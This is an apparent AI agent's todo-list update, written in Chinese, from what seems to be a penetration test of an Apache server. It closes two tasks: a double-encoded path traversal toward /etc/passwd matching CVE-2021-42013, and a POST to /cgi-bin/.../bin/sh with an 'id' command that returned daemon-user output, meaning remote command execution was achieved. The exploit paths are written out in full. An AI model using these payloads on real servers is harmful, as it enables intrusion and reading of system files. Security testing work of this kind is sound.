# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"t1","outcome":"resolved","reason":"请求 /.%2e/.%2e/.%2e/.%2e/.%2e/.%2e/etc/passwd 返回 400，改用双重编码 /.%%32%65 返回 403，证明双重编码路径穿越到达根文件系统但被 Require all denied 阻止，与 CVE-2021-42013 特征一致","refs":["item_id:229","item_id:238"]},{"id":"t2","outcome":"resolved","reason":"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh body 为 echo Content-Type...; id 返回 200 且输出 uid=1(daemon) gid=1(daemon)，已获得任意命令执行","refs":["item_id:254","item_id:304"]}],"current":"t3"}}
```

